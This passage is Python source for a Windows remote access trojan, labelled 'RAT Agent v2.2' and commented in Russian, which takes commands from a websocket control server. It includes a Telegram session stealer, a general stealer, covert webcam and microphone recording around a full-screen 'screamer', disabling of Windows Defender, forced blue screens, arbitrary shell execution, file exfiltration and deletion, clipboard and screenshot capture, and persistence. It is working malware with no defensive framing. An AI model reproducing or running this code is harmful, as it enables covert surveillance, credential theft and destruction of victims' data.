            size = os.path.getsize(zip_path)
            shutil.rmtree(temp, ignore_errors=True)
            log(f"[+] tdata: {len(files)} files, {size} bytes")
            return {"data": data, "files": files, "size": size}
        except Exception as e: return {"error": str(e)}

    def _find(self) -> str:
        paths = [os.path.join(os.environ["APPDATA"], "Telegram Desktop", "tdata")]
        try:
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Classes\tdesktop.tg\DefaultIcon")
            val = winreg.QueryValue(key, None)
            winreg.CloseKey(key)
            paths.insert(0, os.path.join(os.path.dirname(val.split(',')[0].strip('"')), "tdata"))
        except: pass
        for p in paths:
            if os.path.isdir(p): return p
        return None


class Screamer:
    """Скример с записью реакции"""
    
    def run(self, image_b64: str = None, sound_b64: str = None, volume: int = 100, 
            duration: int = 5, record_mode: str = "none", after_action: str = "none") -> dict:
        
        # Проверка что есть хотя бы один файл
        if not image_b64 and not sound_b64:
            return {"error": "Добавьте фото или звук"}
        
        log(f"[*] Screamer: vol={volume}%, dur={duration}s, rec={record_mode}, after={after_action}, has_image={bool(image_b64)}, has_sound={bool(sound_b64)}")
        
        temp_dir = os.path.join(tempfile.gettempdir(), f"scr_{uuid.uuid4().hex[:6]}")
        os.makedirs(temp_dir, exist_ok=True)
        
        try:
            # Сохраняем картинку если есть
            image_path = None
            if image_b64:
                image_path = os.path.join(temp_dir, "screamer.png")
                with open(image_path, 'wb') as f:
                    f.write(base64.b64decode(image_b64))
            
            # Сохраняем звук если есть
            sound_path = None
            if sound_b64:
                sound_path = os.path.join(temp_dir, "screamer.mp3")
                with open(sound_path, 'wb') as f:
                    f.write(base64.b64decode(sound_b64))
            
            # Устанавливаем громкость только если есть звук
            if sound_path:
                self._set_volume(volume)
            
            # Начинаем запись если нужно (запускаем ДО показа скримера)
            recording_process = None
            recording_path = None
            if record_mode != "none":
                # Определяем расширение файла в зависимости от режима
                if record_mode == "audio":
                    recording_path = os.path.join(temp_dir, "reaction.wav")
                else:
                    recording_path = os.path.join(temp_dir, "reaction.mp4")
                
                recording_process = self._start_recording(record_mode, recording_path, duration)
                if not recording_process:
                    log("[!] Failed to start recording")
                else:
                    log(f"[*] Recording started: {record_mode} -> {recording_path}")
                    # Даем время на запуск записи
                    time.sleep(0.5)
            
            # Запускаем скример (полноэкранное окно + звук)
            self._show_screamer(image_path, sound_path, duration)
            
            # Ждем окончания записи
            recording_data = None
            if recording_process:
                try:
                    # Ждем завершения процесса записи
                    recording_process.wait(timeout=duration + 15)
                    log("[*] Recording process finished")
                except subprocess.TimeoutExpired:
                    log("[!] Recording timeout, killing process")
                    recording_process.kill()
                    recording_process.wait()
                except Exception as e:
                    log(f"[!] Recording error: {e}")
                    try:
                        recording_process.kill()
                    except:
                        pass
                
                # Проверяем и читаем записанный файл
                if recording_path and os.path.exists(recording_path):
                    file_size = os.path.getsize(recording_path)
                    if file_size > 1000:
                        try:
                            with open(recording_path, 'rb') as f:
                                recording_data = base64.b64encode(f.read()).decode()
                            log(f"[+] Reaction recorded: {file_size} bytes")
                        except Exception as e:
                            log(f"[!] Failed to read recording: {e}")
                    else:
                        log(f"[!] Recording file too small: {file_size} bytes")
                else:
                    log("[!] Recording file not found")
            
            # Действие после скримера
            result = {"status": "OK"}
            if recording_data:
                result["recording"] = recording_data
                # Определяем правильное имя файла
                if record_mode == "audio":
                    result["filename"] = "reaction.wav"
                else:
                    result["filename"] = "reaction.mp4"
            
            # Выполняем действие после
            if after_action == "bsod":
                threading.Thread(target=self._do_bsod, daemon=True).start()
            elif after_action == "restart":
                subprocess.Popen("shutdown /r /t 1", shell=True, creationflags=0x08000000)
            elif after_action == "shutdown":
                subprocess.Popen("shutdown /s /t 1", shell=True, creationflags=0x08000000)
            
            return result
            
        except Exception as e:
            log(f"[!] Screamer error: {e}")
            return {"error": str(e)}
        finally:
            shutil.rmtree(temp_dir, ignore_errors=True)
    
    def _set_volume(self, volume: int):
        try:
            from pycaw.pycaw import AudioUtilities, IAudioEndpointVolume
            from comtypes import CLSCTX_ALL
            d = AudioUtilities.GetSpeakers()
            v = d.Activate(IAudioEndpointVolume._iid_, CLSCTX_ALL, None).QueryInterface(IAudioEndpointVolume)
            v.SetMasterVolumeLevelScalar(volume / 100, None)
        except:
            pass
    
    def _start_recording(self, mode: str, output: str, duration: int):
        if not FFmpegManager.is_installed():
            FFmpegManager.install()
        
        ffmpeg = FFmpegManager.get_path()
        devices = FFmpegManager.list_devices()
        # Безопасное получение устройств
        video_devices = devices.get("video", [])
        audio_devices = devices.get("audio", [])
        camera = video_devices[0] if video_devices else None
        mic = audio_devices[0] if audio_devices else None
        
        if mode == "webcam_audio":
            if camera and mic:
                cmd = [ffmpeg, '-y', '-f', 'dshow', '-i', f'video={camera}:audio={mic}',
                       '-t', str(duration), '-c:v', 'libx264', '-preset', 'ultrafast', 
                       '-c:a', 'aac', '-b:a', '128k', output]
            elif camera:
                # Если нет микрофона, записываем только камеру
                cmd = [ffmpeg, '-y', '-f', 'dshow', '-i', f'video={camera}',
                       '-t', str(duration), '-c:v', 'libx264', '-preset', 'ultrafast', output]
            else:
                log("[!] No camera found for webcam_audio")
                return None
        elif mode == "webcam":
            if camera:
                cmd = [ffmpeg, '-y', '-f', 'dshow', '-i', f'video={camera}',
                       '-t', str(duration), '-c:v', 'libx264', '-preset', 'ultrafast', 
                       '-pix_fmt', 'yuv420p', output]
            else:
                log("[!] No camera found for webcam")
                return None
        elif mode == "audio":
            if mic:
                # Если передан .mp4, меняем на .wav
                if output.endswith('.mp4'):
                    output = output.replace('.mp4', '.wav')
                cmd = [ffmpeg, '-y', '-f', 'dshow', '-i', f'audio={mic}',
                       '-t', str(duration), '-acodec', 'pcm_s16le', '-ar', '44100', '-ac', '2', output]
            else:
                log("[!] No microphone found for audio")
                return None
        else:
            return None
        
        log(f"[*] Starting recording: {mode}")
        return subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, creationflags=0x08000000)
    
    def _show_screamer(self, image_path: str = None, sound_path: str = None, duration: int = 5):
        # PowerShell скрипт для полноэкранного отображения
        has_image = image_path and os.path.exists(image_path) if image_path else False
        has_sound = sound_path and os.path.exists(sound_path) if sound_path else False
        
        # Получаем абсолютные пути и экранируем для PowerShell
        if has_image:
            image_path_abs = os.path.abspath(image_path).replace('\\', '/')
        else:
            image_path_abs = ""
            
        if has_sound:
            sound_path_abs = os.path.abspath(sound_path).replace('\\', '/')
        else:
            sound_path_abs = ""
        
        # Строим PowerShell скрипт
        ps_parts = ['Add-Type -AssemblyName System.Windows.Forms', 'Add-Type -AssemblyName presentationCore', '']
        
        if has_sound:
            ps_parts.append('$player = New-Object System.Windows.Media.MediaPlayer')
            ps_parts.append(f'$player.Open([Uri]"file:///{sound_path_abs}")')
            ps_parts.append('$player.Volume = 1.0')
            ps_parts.append('$player.Play()')
        else:
            ps_parts.append('$player = $null')
        
        ps_parts.append('')
        
        if has_image:
            ps_parts.append('$form = New-Object System.Windows.Forms.Form')
            ps_parts.append('$form.FormBorderStyle = "None"')
            ps_parts.append('$form.WindowState = "Maximized"')
            ps_parts.append('$form.TopMost = $true')
            ps_parts.append('$form.BackColor = [System.Drawing.Color]::Black')
            ps_parts.append('$form.ShowInTaskbar = $false')
            ps_parts.append('')
            ps_parts.append(f'$img = [System.Drawing.Image]::FromFile("{image_path_abs}")')
            ps_parts.append('$pb = New-Object System.Windows.Forms.PictureBox')
            ps_parts.append('$pb.Dock = "Fill"')
            ps_parts.append('$pb.SizeMode = "Zoom"')
            ps_parts.append('$pb.Image = $img')
            ps_parts.append('$form.Controls.Add($pb)')
            ps_parts.append('')
            ps_parts.append('$form.KeyPreview = $true')
            ps_parts.append('$form.Add_KeyDown({ param($s, $e) $e.Handled = $true })')
            ps_parts.append('')
            ps_parts.append('$timer = New-Object System.Windows.Forms.Timer')
            ps_parts.append(f'$timer.Interval = {duration * 1000}')
            ps_parts.append('$timer.Add_Tick({')
            ps_parts.append('    if ($player) { $player.Stop(); $player.Close() }')
            ps_parts.append('    $form.Close()')
            ps_parts.append('    $timer.Stop()')
            ps_parts.append('})')
            ps_parts.append('$timer.Start()')
            ps_parts.append('')
            ps_parts.append('[System.Windows.Forms.Application]::Run($form)')
        else:
            # Только звук - ждем завершения
            ps_parts.append('if ($player) {')
            ps_parts.append(f'    Start-Sleep -Seconds {duration}')
            ps_parts.append('    $player.Stop()')
            ps_parts.append('    $player.Close()')
            ps_parts.append('}')
        
        ps = '\n'.join(ps_parts)
        
        # Запускаем скрыто и ждем завершения
        startupinfo = subprocess.STARTUPINFO()
        startupinfo.dwFlags |= subprocess.STARTF_USESHOWWINDOW
        startupinfo.wShowWindow = subprocess.SW_HIDE
        
        p = subprocess.Popen(['powershell', '-WindowStyle', 'Hidden', '-ExecutionPolicy', 'Bypass', '-Command', ps], 
                            creationflags=subprocess.CREATE_NO_WINDOW | 0x08000000,
                            startupinfo=startupinfo)
        p.wait(timeout=duration + 5)
    
    def _do_bsod(self):
        time.sleep(0.5)
        try:
            ctypes.windll.ntdll.RtlAdjustPrivilege(19, 1, 0, ctypes.byref(ctypes.c_bool()))
            ctypes.windll.ntdll.NtRaiseHardError(0xC0000022, 0, 0, 0, 6, ctypes.byref(ctypes.c_ulong()))
        except:
            pass


class Agent:
    def __init__(self):
        self.pc_id = f"{socket.gethostname()}_{uuid.getnode():012x}"[:32]
        self.cwd = os.path.expanduser("~")
        self.ws = None
        self.streamer = RTMPStreamer()
        self.recorder = VideoRecorder()
        self.audio_recorder = AudioRecorder()
        self.stealer = Stealer()
        self.tg_stealer = TelegramStealer()
        log(f"[*] Agent: {self.pc_id}")

    def get_info(self) -> dict:
        info = {"hostname": socket.gethostname(), "ip": "?", "os_info": "Windows",
                "cpu_info": "?", "gpu_info": "?", "ram_total": "?", "disks_info": ""}
        try: info["ip"] = socket.gethostbyname(socket.gethostname())
        except: pass
        try:
            import psutil
            info["cpu_info"] = f"{psutil.cpu_count()} cores"
            info["ram_total"] = f"{psutil.virtual_memory().total // (1024**3)} GB"
        except: pass
        try:
            import wmi
            c = wmi.WMI()
            for o in c.Win32_OperatingSystem(): info["os_info"] = o.Caption
            for cpu in c.Win32_Processor(): info["cpu_info"] = cpu.Name
            for gpu in c.Win32_VideoController(): info["gpu_info"] = gpu.Name; break
        except: pass
        return info

    async def handle(self, data: dict) -> dict:
        cmd = data.get("command", "")
        p = data.get("params", {})
        log(f"[CMD] {cmd}")
        h = getattr(self, f"cmd_{cmd}", None)
        if h:
            try: return await h(p) if asyncio.iscoroutinefunction(h) else h(p)
            except Exception as e: log(f"[!] Error: {e}"); return {"error": str(e)}
        return {"error": f"Unknown: {cmd}"}

    # === STREAMING ===
    def cmd_start_screen_stream(self, p): return self.streamer.start_screen(p.get("stream_key", ""), p.get("platform", "twitch"))
    def cmd_start_webcam_stream(self, p): return self.streamer.start_webcam(p.get("stream_key", ""), p.get("platform", "twitch"))
    def cmd_stop_all(self, p): return self.streamer.stop()
    def cmd_install_ffmpeg(self, p): return FFmpegManager.install()

    # === RECORDING ===
    def cmd_record_screen(self, p): return self.recorder.record_screen(int(p.get("duration", 10)))
    def cmd_record_webcam(self, p): return self.recorder.record_webcam(int(p.get("duration", 10)))
    def cmd_record_audio(self, p): return self.audio_recorder.record(int(p.get("duration", 10)))

    # === QUALITY ===
    def cmd_set_stream_quality(self, p):
        global current_stream_quality
        q = p.get("quality", "720p30")
        if q in QUALITY_PRESETS["stream"]:
            current_stream_quality = q
            preset = QUALITY_PRESETS["stream"][q]
            return {"status": f"Stream: {q}", "resolution": preset["resolution"], "fps": preset["fps"], "bitrate": preset["bitrate"]}
        return {"error": f"Unknown: {q}"}

    def cmd_set_record_quality(self, p):
        global current_record_quality
        q = p.get("quality", "medium")
        if q in QUALITY_PRESETS["record"]:
            current_record_quality = q
            preset = QUALITY_PRESETS["record"][q]
            return {"status": f"Record: {q}", "resolution": preset["resolution"], "fps": preset["fps"]}
        return {"error": f"Unknown: {q}"}

    def cmd_get_quality(self, p):
        sq = QUALITY_PRESETS["stream"][current_stream_quality]
        rq = QUALITY_PRESETS["record"][current_record_quality]
        return {"stream": f"{current_stream_quality} ({sq['resolution']}@{sq['fps']}fps, {sq['bitrate']})",
                "record": f"{current_record_quality} ({rq['resolution']}@{rq['fps']}fps)"}

    # === SCREAMER ===
    def cmd_screamer(self, p):
        return Screamer().run(
            image_b64=p.get("image"),
            sound_b64=p.get("sound"),
            volume=p.get("volume", 100),
            duration=p.get("duration", 5),
            record_mode=p.get("record", "none"),
            after_action=p.get("after", "none")
        )

    # === STEALER ===
    def cmd_stealer(self, p): return {"data": self.stealer.run()}
    def cmd_steal_telegram(self, p): return self.tg_stealer.steal()

    # === NOTIFICATIONS ===
    def cmd_fake_telegram(self, p): return FakeNotification.telegram(p.get("sender", "User"), p.get("message", ""), p.get("color", "#0088cc"))
    def cmd_fake_notification(self, p): return FakeNotification.custom(p.get("app", "App"), p.get("title", ""), p.get("message", ""), p.get("color", "#4a90d9"))

    def cmd_show_message(self, p):
        def show(): ctypes.windll.user32.MessageBoxW(None, p.get("text", ""), p.get("title", "Message"), 0x40040)
        threading.Thread(target=show, daemon=True).start()
        return {"status": "OK"}

    # === POWER ===
    def cmd_lock(self, p): ctypes.windll.user32.LockWorkStation(); return {"status": "Locked"}
    def cmd_shutdown(self, p): subprocess.run("shutdown /s /t 0", shell=True, creationflags=0x08000000); return {"status": "Shutdown"}
    def cmd_restart(self, p): subprocess.run("shutdown /r /t 0", shell=True, creationflags=0x08000000); return {"status": "Restart"}
    def cmd_sleep(self, p): subprocess.run("rundll32.exe powrprof.dll,SetSuspendState 0,1,0", shell=True, creationflags=0x08000000); return {"status": "Sleep"}
    def cmd_hibernate(self, p): subprocess.run("shutdown /h", shell=True, creationflags=0x08000000); return {"status": "Hibernate"}
    def cmd_bsod(self, p):
        try:
            ctypes.windll.ntdll.RtlAdjustPrivilege(19, 1, 0, ctypes.byref(ctypes.c_bool()))
            ctypes.windll.ntdll.NtRaiseHardError(0xC0000022, 0, 0, 0, 6, ctypes.byref(ctypes.c_ulong()))
        except: pass
        return {"status": "BSOD"}

    # === MEDIA ===
    def cmd_screenshot(self, p):
        try:
            import mss
            from PIL import Image
            import io
            with mss.mss() as sct:
                img = sct.grab(sct.monitors[0])
                pil = Image.frombytes('RGB', img.size, img.bgra, 'raw', 'BGRX')
                buf = io.BytesIO()
                pil.save(buf, 'PNG', optimize=True)
                return {"data": base64.b64encode(buf.getvalue()).decode()}
        except Exception as e: return {"error": str(e)}

    def cmd_webcam_photo(self, p):
        try:
            import cv2
            cap = cv2.VideoCapture(0, cv2.CAP_DSHOW)
            cap.set(cv2.CAP_PROP_FRAME_WIDTH, 1280)
            cap.set(cv2.CAP_PROP_FRAME_HEIGHT, 720)
            time.sleep(0.5)
            ret, frame = cap.read()
            cap.release()
            if ret:
                _, buf = cv2.imencode('.jpg', frame, [cv2.IMWRITE_JPEG_QUALITY, 85])
                return {"data": base64.b64encode(buf).decode()}
            return {"error": "Camera failed"}
        except Exception as e: return {"error": str(e)}

    # === SOUND ===
    def cmd_vol_max(self, p):
        try:
            from pycaw.pycaw import AudioUtilities, IAudioEndpointVolume
            from comtypes import CLSCTX_ALL
            d = AudioUtilities.GetSpeakers()
            v = d.Activate(IAudioEndpointVolume._iid_, CLSCTX_ALL, None).QueryInterface(IAudioEndpointVolume)
            v.SetMasterVolumeLevelScalar(1.0, None)
            return {"status": "Volume: 100%"}
        except Exception as e: return {"error": str(e)}

    def cmd_vol_min(self, p):
        try:
            from pycaw.pycaw import AudioUtilities, IAudioEndpointVolume
            from comtypes import CLSCTX_ALL
            d = AudioUtilities.GetSpeakers()
            v = d.Activate(IAudioEndpointVolume._iid_, CLSCTX_ALL, None).QueryInterface(IAudioEndpointVolume)
            v.SetMasterVolumeLevelScalar(0.0, None)
            return {"status": "Volume: 0%"}
        except Exception as e: return {"error": str(e)}

    # === SECURITY ===
    def cmd_disable_defender(self, p):
        subprocess.run(["powershell", "-Command", "Set-MpPreference -DisableRealtimeMonitoring $true"], capture_output=True, creationflags=0x08000000)
        return {"status": "Defender disabled"}

    def cmd_processes(self, p):
        try:
            import psutil
            ps = [f"{x.pid:>6} | {x.name()[:25]:<25} | {x.cpu_percent():>5}% | {x.memory_percent():>5.1f}%" for x in list(psutil.process_iter())[:50]]
            return {"processes": "\n".join(ps)}
        except Exception as e: return {"error": str(e)}

    def cmd_kill_process(self, p):
        try:
            import psutil
            t = p.get("process", "")
            for x in psutil.process_iter():
                if (t.isdigit() and x.pid == int(t)) or x.name().lower() == t.lower():
                    x.kill()
                    return {"status": f"Killed: {t}"}
            return {"error": "Not found"}
        except Exception as e: return {"error": str(e)}

    def cmd_close_taskmgr(self, p):
        subprocess.run("taskkill /f /im taskmgr.exe", shell=True, creationflags=0x08000000)
        return {"status": "Closed"}

    def cmd_full_report(self, p):
        try:
            import psutil
            r = f"CPU: {psutil.cpu_percent(1)}% | {psutil.cpu_count()} cores\n"
            m = psutil.virtual_memory()
            r += f"RAM: {m.used//(1024**3)}/{m.total//(1024**3)}GB ({m.percent}%)\n"
            for x in psutil.disk_partitions():
                try:
                    u = psutil.disk_usage(x.mountpoint)
                    r += f"{x.device}: {u.used//(1024**3)}/{u.total//(1024**3)}GB\n"
                except: pass
            return {"report": r}
        except Exception as e: return {"error": str(e)}

    # === PERSISTENCE ===
    def cmd_selfdestruct(self, p): remove_persistence(); sys.exit(0)
    def cmd_uninstall(self, p): return {"status": "OK" if remove_persistence() else "Failed"}
    def cmd_reinstall(self, p): return {"status": "OK" if install_persistence() else "Failed"}

    # === NETWORK ===
    def cmd_open_url(self, p):
        import webbrowser
        webbrowser.open(p.get("url", ""))
        return {"status": "Opened"}

    # === CLIPBOARD ===
    def cmd_clipboard_get(self, p):
        try:
            import pyperclip
            return {"text": pyperclip.paste()}
        except: return {"text": ""}

    def cmd_clipboard_set(self, p):
        try:
            import pyperclip
            pyperclip.copy(p.get("text", ""))
            return {"status": "OK"}
        except Exception as e: return {"error": str(e)}

    # === FUN ===
    def cmd_execute_cmd(self, p):
        try:
            r = subprocess.run(p.get("cmd", ""), shell=True, capture_output=True, text=True, timeout=30, creationflags=0x08000000)
            return {"output": (r.stdout + r.stderr) or "OK"}
        except Exception as e: return {"error": str(e)}

    def cmd_cmdbomb(self, p):
        for _ in range(30): subprocess.Popen("cmd.exe", creationflags=subprocess.CREATE_NEW_CONSOLE)
        return {"status": "Bomb"}

    def cmd_altf4(self, p):
        try:
            import pyautogui
            pyautogui.hotkey('alt', 'F4')
            return {"status": "OK"}
        except Exception as e: return {"error": str(e)}

    def cmd_minimize(self, p):
        try:
            import pyautogui
            pyautogui.hotkey('win', 'd')
            return {"status": "OK"}
        except Exception as e: return {"error": str(e)}

    # === FILES ===
    def cmd_list_dir(self, p):
        try:
            items = [f"{'[D]' if os.path.isdir(os.path.join(self.cwd, f)) else '[F]'} {f}" for f in os.listdir(self.cwd)[:100]]
            return {"path": self.cwd, "files": "\n".join(items)}
        except Exception as e: return {"error": str(e)}

    def cmd_change_dir(self, p):
        path = p.get("path", "")
        if path == "..": self.cwd = os.path.dirname(self.cwd)
        elif os.path.isabs(path) and os.path.isdir(path): self.cwd = path
        elif os.path.isdir(os.path.join(self.cwd, path)): self.cwd = os.path.join(self.cwd, path)
        else: return {"error": "Path not found"}
        return self.cmd_list_dir({})

    def cmd_download_file(self, p):
        path = p.get("path", "")
        if not os.path.isabs(path): path = os.path.join(self.cwd, path)
        if os.path.isfile(path):
            with open(path, 'rb') as f: return {"data": base64.b64encode(f.read()).decode(), "filename": os.path.basename(path)}
        return {"error": "Not found"}

    def cmd_create_folder(self, p):
        try:
            os.makedirs(os.path.join(self.cwd, p.get("name", "new")), exist_ok=True)
            return {"status": "Created"}
        except Exception as e: return {"error": str(e)}

    def cmd_delete(self, p):
        path = p.get("path", "")
        if not os.path.isabs(path): path = os.path.join(self.cwd, path)
        try:
            if os.path.isfile(path): os.remove(path)
            elif os.path.isdir(path): shutil.rmtree(path)
            return {"status": "Deleted"}
        except Exception as e: return {"error": str(e)}

    async def run(self):
        while True:
            try:
                log(f"[*] Connecting to {WS_SERVER}...")
                async with websockets.connect(WS_SERVER, ping_interval=30, ping_timeout=10, max_size=50*1024*1024) as ws:
                    self.ws = ws
                    log("[+] Connected!")
                    
                    # Регистрация на сервере
                    await self._register(ws)
                    
                    # Запускаем heartbeat и проверку регистрации
                    hb = asyncio.create_task(self._heartbeat(ws))
                    check = asyncio.create_task(self._check_registration_loop(ws))
                    
                    try:
                        async for msg in ws:
                            data = json.loads(msg)
                            msg_type = data.get("type")
                            
                            if msg_type == "ping":
                                await ws.send(json.dumps({"type": "pong"}))
                                continue
                            
                            if msg_type == "need_register":
                                # Сервер просит перерегистрацию (ПК удален из БД)
                                log("[!] Server requested re-registration")
                                await self._register(ws)
                                continue
                            
                            result = await self.handle(data)
                            await ws.send(json.dumps({"type": "response", "id": data.get("id"), "result": result}))
                    finally:
                        hb.cancel()
                        check.cancel()
            except Exception as e:
                log(f"[-] Error: {e}")
            self.ws = None
            log(f"[*] Reconnecting in {RECONNECT_DELAY}s...")
            await asyncio.sleep(RECONNECT_DELAY)

    async def _register(self, ws):
        """Регистрация на сервере"""
        await ws.send(json.dumps({"type": "register", "pc_id": self.pc_id, "info": self.get_info()}))
        response = await ws.recv()
        resp_data = json.loads(response)
        
        if resp_data.get("status") == "registered":
            if resp_data.get("new"):
                log("[+] Registered as NEW PC in database")
            else:
                log("[+] Registered (exists in database)")
        else:
            log(f"[!] Registration response: {resp_data}")

    async def _heartbeat(self, ws):
        """Heartbeat каждые 25 секунд"""
        while True:
            await asyncio.sleep(25)
            try:
                await ws.send(json.dumps({"type": "heartbeat"}))
            except:
                break

    async def _check_registration_loop(self, ws):
        """Проверка регистрации в БД каждые 15 секунд"""
        while True:
            await asyncio.sleep(15)
            try:
                # Отправляем запрос на проверку
                await ws.send(json.dumps({"type": "check_db", "pc_id": self.pc_id}))
            except:
                break

    async def check_registered(self) -> bool:
        """Проверка регистрации на сервере (отдельное соединение)"""
        try:
            async with websockets.connect(WS_SERVER, close_timeout=5) as ws:
                await ws.send(json.dumps({"type": "check", "pc_id": self.pc_id}))
                response = await asyncio.wait_for(ws.recv(), timeout=5)
                data = json.loads(response)
                return data.get("exists", False)
        except:
            return False


if __name__ == "__main__":
    log("=" * 50)
    log("  RAT Agent v2.2")
    log("=" * 50)
    asyncio.run(Agent().run())
